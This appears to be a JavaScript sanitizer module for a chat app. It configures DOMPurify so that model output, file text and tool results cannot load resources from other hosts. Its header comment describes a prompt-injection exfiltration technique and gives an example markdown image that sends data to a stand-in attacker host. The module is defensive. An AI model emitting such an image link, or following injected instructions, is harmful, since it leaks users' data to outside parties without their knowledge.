/**
 * The DOMPurify every part of the chat renders with.
 *
 * Model output, file text and tool results all pass through here. DOMPurify
 * removes scripts, but by default it keeps markup that makes the browser fetch a
 * URL on its own. An injected instruction can use that to send data out: the
 * model writes `![](https://attacker.example/?d=<data>)` and rendering the answer
 * delivers it, with no click. So nothing rendered may load from another host:
 * a remote image becomes a link the reader can choose to open, and every other
 * self-loading attribute is removed.
 */

import DOMPurify from "dompurify";
import { vectorIconHtml } from "./vectorIcons.js";

const LOADING_ATTRS = ["src", "srcset", "poster", "background", "data", "action", "formaction"];
const CSS_FETCH = /url\s*\(|image-set\s*\(|@import|\\/i;

/** Same-origin paths, inline data and blob URLs. `//host` and `\\host` are remote. */
export function isLocalResource(value) {
	const url = String(value || "").trim();
	if (!url) return true;
	if (/^(data:image\/|blob:)/i.test(url)) return true;
	try {
		const base = globalThis.location?.origin;
		const origin = base && base !== "null" ? base : "http://lumen.invalid";
		return new URL(url, `${origin}/`).origin === origin;
	} catch {
		return false;
	}
}

function isRemoteSet(value) {
	return String(value)
		.split(",")
		.some((entry) => !isLocalResource(entry.trim().split(/\s+/)[0]));
}

function linkFor(img) {
	const url = img.getAttribute("src") || "";
	const link = img.ownerDocument.createElement("a");
	let host = "";
	try {
		host = new URL(url, "http://lumen.invalid/").host;
	} catch {
		host = "";
	}
	link.setAttribute("href", url);
	link.setAttribute("target", "_blank");
	link.setAttribute("rel", "noopener noreferrer nofollow");
	link.setAttribute("class", "md-remote-image");
	const alt = img.getAttribute("alt");
	link.innerHTML = vectorIconHtml("image", { size: 14 });
	link.append(` ${alt ? `${alt} — ` : ""}image on ${host || "another site"} (open)`);
	return link;
}

function stripRemote(node) {
	if (!node.getAttribute) return;
	const tag = node.nodeName.toLowerCase();

	if (tag === "img" && !isLocalResource(node.getAttribute("src"))) {
		if (/^https?:|^\/\//i.test(node.getAttribute("src").trim()) && node.parentNode) {
			node.replaceWith(linkFor(node));
		} else {
			node.remove();
		}
		return;
	}
	for (const name of LOADING_ATTRS) {
		const value = node.getAttribute(name);
		if (value === null) continue;
		if (name === "srcset" ? isRemoteSet(value) : !isLocalResource(value)) {
			node.removeAttribute(name);
		}
	}
	// SVG <image>/<use> load through href; an anchor's href waits for a click.
	if (tag !== "a" && tag !== "area") {
		for (const name of ["href", "xlink:href"]) {
			const value = node.getAttribute(name);
			if (value !== null && !isLocalResource(value)) node.removeAttribute(name);
		}
	}
	const style = node.getAttribute("style");
	if (style && CSS_FETCH.test(style)) node.removeAttribute("style");
	for (const name of ["fill", "stroke", "filter", "mask", "clip-path", "cursor"]) {
		const value = node.getAttribute(name);
		if (value && /url\s*\(\s*['"]?(?!#)/i.test(value)) node.removeAttribute(name);
	}
}

const purifier = DOMPurify;

purifier.addHook("uponSanitizeElement", (node, data) => {
	// A stylesheet or a form in an answer can fetch or post on its own.
	if (data.tagName === "style" || data.tagName === "form") node.remove();
});
purifier.addHook("afterSanitizeAttributes", stripRemote);

export default purifier;
